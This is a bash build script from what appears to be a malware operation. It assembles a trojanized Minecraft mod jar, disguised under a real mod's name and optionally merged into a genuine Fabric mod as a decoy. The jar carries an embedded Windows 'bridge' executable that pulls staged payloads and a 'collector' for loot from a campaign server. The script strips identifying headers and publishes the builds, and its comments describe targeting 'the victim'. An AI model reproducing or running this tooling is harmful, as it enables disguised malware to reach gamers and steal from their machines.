#!/usr/bin/env bash
# build_jar_binder.sh — build the Minecraft mod-jar binder for the current build.
#
#   build_jar_binder.sh --name "Sodium-0.5.8.jar" [--decoy realmod.jar] [--build <id>]
#
# Unlike the RTLO exe binders this is a REAL jar: the victim drops it in
# mods/, the loader initializes our entrypoint, and the embedded bridge runs
# the chain. With --decoy (a real Fabric mod) the mod keeps working and our
# entrypoint is merged into its metadata.
#
# Steps:
#   1. bake campaign values into src/binder/binder_strings.cpp
#   2. compile + link the bridge exe (same flags as build_binder.sh)
#   3. javac the loader class
#   4. assemble the jar (metadata merge or fresh) with the bridge embedded
#   5. publish to /srv/payload/<build>/binders/
set -euo pipefail

exec 8>/var/lock/rbh-rotate.lock
flock -n 8 || { echo "[!] rotation in progress, cannot build binder now"; exit 1; }

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "$ROOT"

BUILD="build/linux"
OUT="out"
SYSROOT="${MSVC_SYSROOT:-/opt/msvc-sysroot/windows-msvc-sysroot}"
INC="$SYSROOT/include"
LIB="$SYSROOT/lib/x86_64-unknown-windows-msvc"
TRIPLE="x86_64-pc-windows-msvc"

NAME=""; DECOY=""; BUILD_ID=""
while [[ $# -gt 0 ]]; do
    case "$1" in
        --name) NAME="$2"; shift 2;;
        --decoy) DECOY="$2"; shift 2;;
        --build) BUILD_ID="$2"; shift 2;;
        *) echo "[!] unknown arg $1" >&2; exit 1;;
    esac
done

[[ "$NAME" == *.jar ]] || { echo "[!] --name must end in .jar" >&2; exit 1; }

if [[ -z "$BUILD_ID" ]]; then
    BUILD_ID="$(grep '^build=' /srv/payload/manifest.txt | cut -d= -f2)"
fi
[[ "$BUILD_ID" =~ ^rbh-[0-9]{8}-[0-9]{4}$ ]] || { echo "[!] bad build id: $BUILD_ID" >&2; exit 1; }

# shellcheck disable=SC1090
source config/campaign.conf

command -v javac >/dev/null || { echo "[!] javac missing — apt-get install default-jdk-headless" >&2; exit 1; }

# 1. Bake campaign values + current build paths (same slots as the exe binder).
python3 tools/set_strings.py --cpp src/binder/binder_strings.cpp \
    --base "$BASE_URL" --key "$KEY" --launch "$(grep '^launch=' /srv/payload/manifest.txt | cut -d= -f2)" \
    --stage1-path "/$BUILD_ID/stage1.bin" \
    --stage2-path "/$BUILD_ID/stage2.bin" \
    --host-path "/$BUILD_ID/host.exe" \
    --dll-path "/$BUILD_ID/payload.dll" \
    --loot-path "/$BUILD_ID/collector.exe" \
    --loot-helper "" \
    --build-id "$BUILD_ID"

# 2. Bridge exe (same recipe as build_binder.sh, no resources/icon needed).
mkdir -p "$BUILD/binder" "$OUT/binders"
export INCLUDE="$INC" LIB="$LIB"
CFLAGS=(--target="$TRIPLE" /nologo /W4 /permissive- /O2 /MT /GS /Gy /EHsc
    /Zc:inline /Zc:strictStrings /Zc:throwingNew
    /D"_CRT_SECURE_NO_WARNINGS" /D"_WINSOCK_DEPRECATED_NO_WARNINGS"
    /D"NOMINMAX" /D"_WIN32_WINNT=0x0A00" /D"WIN32_LEAN_AND_MEAN"
    /D"_ALLOW_COMPILER_AND_STL_VERSION_MISMATCH" /D"RBH_JAR_BRIDGE=1"
    /I"$INC" /I"$INC/c++/msvcstl" /I"src/common" /I"src/binder")

clang-cl "${CFLAGS[@]}" /c "src/binder/binder_main.cpp" /Fo:"$BUILD/binder/binder_main.obj"
clang-cl "${CFLAGS[@]}" /c "src/binder/binder_strings.cpp" /Fo:"$BUILD/binder/binder_strings.obj"
lld-link /SUBSYSTEM:WINDOWS,6.00 /ENTRY:wWinMainCRTStartup /DYNAMICBASE /NXCOMPAT \
    /INCREMENTAL:NO /OPT:REF /OPT:ICF /OUT:"$OUT/binders/bridge_$BUILD_ID.exe" \
    "$BUILD/binder/binder_main.obj" "$BUILD/binder/binder_strings.obj" \
    winhttp.lib shell32.lib kernel32.lib
python3 tools/wipe_rich.py "$OUT/binders/bridge_$BUILD_ID.exe"

# 3. Loader class. Java 8 bytecode runs on every JVM Minecraft ships on;
#    newer javac releases may refuse --release 8, so fall back to 11.
rm -rf "$BUILD/jar" && mkdir -p "$BUILD/jar"
javac --release 8 -d "$BUILD/jar" src/jar_binder/RbhLoader.java 2>/dev/null \
    || javac --release 11 -d "$BUILD/jar" src/jar_binder/RbhLoader.java

# 4. Assemble.
JAR_OUT="$OUT/binders/$NAME"
python3 tools/make_jar_binder.py \
    --name "$NAME" \
    --class-dir "$BUILD/jar" \
    --bridge "$OUT/binders/bridge_$BUILD_ID.exe" \
    --decoy "$DECOY" \
    --out "$JAR_OUT"

# 5. Publish.
mkdir -p "/srv/payload/$BUILD_ID/binders"
cp -f "$JAR_OUT" "/srv/payload/$BUILD_ID/binders/"
echo "[+] binder published: /srv/payload/$BUILD_ID/binders/$NAME"
stat -c '    %n: %s bytes' "/srv/payload/$BUILD_ID/binders/$NAME"
